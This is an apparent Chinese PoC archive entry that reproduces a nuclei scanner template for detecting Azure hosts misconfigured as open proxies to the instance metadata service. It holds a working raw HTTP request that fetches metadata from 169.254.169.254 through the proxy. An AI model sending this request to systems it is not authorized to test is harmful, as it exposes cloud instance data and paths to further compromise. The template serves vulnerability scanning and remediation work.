---
title: 'metadata-service-azure: Microsoft Azure Cloud Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: metadata service azure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-azure.yaml
biupoc_url: https://poc.biu.life/ti/29zYFZQs7129Hx3IjeUItAEgTW8iGCdObeOcuR-x3jSyVJt4R7_TbzFKBEC9bOYbXKNjIsliDk7rFW5NTx00G06CC86ak27JbmKj3CwvwHHJ
references:
- https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-tool
- https://learn.microsoft.com/en-us/azure/virtual-machines/metadata-security-protocol/overview
- https://blog.matrixpost.net/what-is-the-azure-instance-metadata-service-imds/
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-certissues
- https://www.tenable.com/blog/the-azure-metadata-protection-you-didnt-know-was-there
- https://cybercx.com.au/blog/azure-ssrf-metadata/
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-connection
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
---

# metadata-service-azure: Microsoft Azure Cloud Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/29zYFZQs7129Hx3IjeUItAEgTW8iGCdObeOcuR-x3jSyVJt4R7_TbzFKBEC9bOYbXKNjIsliDk7rFW5NTx00G06CC86ak27JbmKj3CwvwHHJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：metadata service azure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Microsoft Azure cloud host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-azure

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Microsoft Azure Cloud Metadata Service Check
  author: sullo
  severity: critical
  description: The Microsoft Azure cloud host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://docs.microsoft.com/en-us/azure/virtual-machines/linux/instance-metadata-service?tabs=windows
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,azure,microsoft,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/metadata/instance?api-version=2021-02-01 HTTP/1.1
        Host: {{hostval}}
        Metadata: true

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "osType"
          - "ipAddress"
        condition: and
# digest: 4a0a00473045022100efd4e36d47e73a9acea4341c1852f4e45590a4cc1bdd8c02668ee1de3c4a70090220366f8841a2421abc5bee134cf7a5aecf3302cbba3944c1f1a633d4cff4abb981:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-azure-microsoft-azure-cloud-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-azure-microsoft-azure-cloud-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-azure.yaml
- https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-tool
- https://learn.microsoft.com/en-us/azure/virtual-machines/metadata-security-protocol/overview
- https://blog.matrixpost.net/what-is-the-azure-instance-metadata-service-imds/
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-certissues
- https://www.tenable.com/blog/the-azure-metadata-protection-you-didnt-know-was-there
- https://cybercx.com.au/blog/azure-ssrf-metadata/
- https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/windows-vm-imds-connection
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
